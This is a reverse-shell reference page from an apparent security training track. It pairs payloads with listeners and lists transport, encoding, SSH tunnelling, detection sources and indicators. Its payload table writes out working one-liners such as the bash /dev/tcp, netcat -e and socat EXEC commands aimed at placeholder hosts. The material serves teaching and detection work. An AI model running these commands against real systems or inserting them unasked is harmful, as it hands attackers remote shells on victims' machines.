# Reverse shell reference: commands, listeners and sources

A compact operator and defender reference for the track. Every command is a documentation example for an isolated, authorized lab. The lab does not execute any of them.

## Payload and listener pairs

| Target | Payload shape | Listener shape |
|---|---|---|
| Linux + Bash | `bash -i >& /dev/tcp/LHOST/LPORT 0>&1` | `nc -lvn LPORT` |
| Linux + netcat | `nc LHOST LPORT -e /bin/sh` | `nc -lvn LPORT` |
| Linux + socat | `socat TCP:LHOST:LPORT EXEC:/bin/sh,pty,stderr,setsid,sigint,sane` | `socat TCP-LISTEN:LPORT,reuseaddr -` |
| Linux + Python | socket + `dup2` + `subprocess` | `nc -lvn LPORT` |
| Windows + PowerShell | `TcpClient` + stream loop | `nc -lvn LPORT` or framework handler |
| Windows + netcat | `nc.exe LHOST LPORT -e cmd.exe` | `nc -lvn LPORT` |
| PHP web app | `fsockopen` + `exec` | `nc -lvn LPORT` |
| Java web app | `Socket` + `ProcessBuilder` | `nc -lvn LPORT` |
| TLS-wrapped | `socat` or `openssl s_client` | `socat OPENSSL-LISTEN:...` |
| Framework | MSFVenom payload | matching multi/handler |

Replace `LHOST` and `LPORT` with your lab listener. Never use a real external address in a training note.

## Direction and transport

| Choice | Command shape | Notes |
|---|---|---|
| Bind shell | target listens, operator connects | Needs inbound reachability |
| Reverse shell | target connects out | Needs egress and a listener |
| TCP | default | Reliable, ordered |
| UDP | `-u` or `/dev/udp` | Poor for interactive shells |
| TLS | `openssl`/`socat` wrapper | Must match on both sides |
| SSH remote forward | `ssh -R` | Authenticated, encrypted, not a shell |
| HTTP polling | framework-specific | Proxy-friendly, higher latency |

## Encoding

| Encoding | Use | Trap |
|---|---|---|
| Base64 (UTF-8) | Transport through quote-sensitive channels | Not encryption |
| Base64 (UTF-16LE) | PowerShell `-EncodedCommand` | UTF-8 base64 fails |
| URL encoding | Web forms and query strings | Count decoders |
| Double URL | Two decoding layers | Encode twice only if decoded twice |
| JSON escaping | API bodies | Escape for JSON and shell |
| Hex | Binary/text transport | Larger, still reversible |

## Listener options

| Tool | Option | Effect |
|---|---|---|
| `nc` | `-l` | Listen |
| `nc` | `-v` | Verbose |
| `nc` | `-n` | Numeric addresses |
| `nc` | `-p` | Port (build-dependent) |
| `nc` | `-k` | Keep listening (build-dependent) |
| `ncat` | `--ssl` | TLS |
| `ncat` | `--sh-exec` | Execute a program |
| `socat` | `reuseaddr` | Reuse the address |
| `socat` | `fork` | Handle multiple connections |
| `socat` | `pty` | Allocate a PTY |
| `socat` | `setsid` | New session |
| `socat` | `stderr` | Include stderr |
| `socat` | `sigint` | Pass Ctrl-C |
| `rlwrap` | `-cAr` | Line editing and history |

## SSH tunnel options

| Option | Effect |
|---|---|
| `ssh -R 8080:localhost:80 relay` | Relay listens on 8080, forwards to target local 80 |
| `GatewayPorts no` | Relay listener on loopback only |
| `GatewayPorts clientspecified` | Client may choose the bind address |
| `AllowTcpForwarding remote` | Permit remote forwards |
| `PermitOpen host:port` | Restrict the forward destination |
| `PermitListen [host:]port` | Restrict the relay listener |
| `ExitOnForwardFailure=yes` | Fail if the forward is rejected |
| `ServerAliveInterval=30` | Keepalive |
| `autossh -M 0` | Reconnect without the monitor port |
| `restrict,no-pty,permitopen=...` | Constrain a tunnel key |

## Detection data sources

| Source | What it shows |
|---|---|
| EDR process tree | Parent/child, user, command line |
| auditd `execve` | Process execution |
| auditd `connect`/`dup2` | Network and descriptor behavior |
| `/proc/<pid>/fd` | Socket and PTY state |
| `ss -tnp` | Established connections and owners |
| `ss -ltnp` | Listening sockets |
| NetFlow / VPC flow logs | Direction, bytes, destination |
| DNS logs | Listener resolution |
| Zeek / PCAP | Protocol and payload metadata |
| Application logs | Entry vector |
| Firewall logs | Allowed/denied egress |

## Common indicators

| Indicator | Context |
|---|---|
| `bash -i`, `sh -i` | Interactive shell |
| `/dev/tcp`, `/dev/udp` | Bash pseudo-device |
| `nc -e`, `ncat --sh-exec`, `socat EXEC` | Listener/exec pattern |
| `python -c` with socket/dup2 | Python payload |
| `powershell -EncodedCommand` | Encoded PowerShell |
| `curl` piped to `sh`, `iwr` piped to `iex` | Fetch-and-run |
| `setsid`, `nohup`, `script` | Session persistence or PTY |
| fd 0/1/2 same socket | Reverse shell |
| new listening socket on a service account | Bind shell |
| remote forward in sshd log | SSH tunnel |

## Exit and error strings

| String | Layer | Meaning |
|---|---|---|
| `Connection refused` | Listener | Reachable host, no listener |
| `Connection timed out` | Path | Route, NAT or firewall |
| `No route to host` | Path | Routing/firewall rejection |
| `bind: Address already in use` | Listener | Port owned by another process |
| `not a tty` | TTY | No PTY |
| `stty: standard input: not a tty` | TTY | `stty` on a non-terminal |
| `unknown terminal type` | TERM | terminfo entry missing |
| `Permission denied` | Execution | User cannot execute the file |
| `command not found` | Runtime | Binary not present or not in PATH |
| `Broken pipe` | Session | Peer closed |
| `Connection reset by peer` | Session | Middlebox or peer reset |

## RFCs and standards

- [RFC 9293 — TCP](https://www.rfc-editor.org/rfc/rfc9293)
- [RFC 768 — UDP](https://www.rfc-editor.org/rfc/rfc768)
- [RFC 4648 — Base16, Base32 and Base64](https://www.rfc-editor.org/rfc/rfc4648)
- [RFC 3986 — URI Generic Syntax](https://www.rfc-editor.org/rfc/rfc3986)
- [RFC 8259 — JSON](https://www.rfc-editor.org/rfc/rfc8259)
- [RFC 4254 — SSH Connection Protocol](https://www.rfc-editor.org/rfc/rfc4254)
- [RFC 8446 — TLS 1.3](https://www.rfc-editor.org/rfc/rfc8446)

## Primary tools and documentation

- [OpenBSD nc](https://man.openbsd.org/nc)
- [Ncat — Nmap](https://nmap.org/book/ncat-man.html)
- [socat](https://www.dest-unreach.org/socat/doc/socat.html)
- [rlwrap](https://github.com/hanslub42/rlwrap)
- [OpenSSL](https://docs.openssl.org/)
- [Metasploit documentation](https://docs.metasploit.com/)
- [PayloadsAllTheThings (community catalogue)](https://github.com/swisskyrepo/PayloadsAllTheThings)
- [revshells.com (reference workflow)](https://www.revshells.com/)
- [MITRE ATT&CK](https://attack.mitre.org/)
- [NIST SP 800-61 — Incident response](https://csrc.nist.gov/pubs/sp/800/61/r2/final)
- [NIST SP 800-115 — Technical security testing](https://csrc.nist.gov/pubs/sp/800/115/final)
- [MITRE ATT&CK — T1059](https://attack.mitre.org/techniques/T1059/)
- [MITRE ATT&CK — T1071](https://attack.mitre.org/techniques/T1071/)
- [MITRE ATT&CK — T1021.004 SSH](https://attack.mitre.org/techniques/T1021/004/)

## Simulate it

- [Reverse callback](#/sim/revshell-reverse-callback)
- [Listeners](#/sim/revshell-listener)
- [TTY upgrade](#/sim/revshell-tty-upgrade)
- [SSH reverse tunnel](#/sim/revshell-ssh-tunnel)
- [Detection and response](#/sim/revshell-detect-respond)

Next: [Reverse shell glossary](#/learn/revshell-glossary).
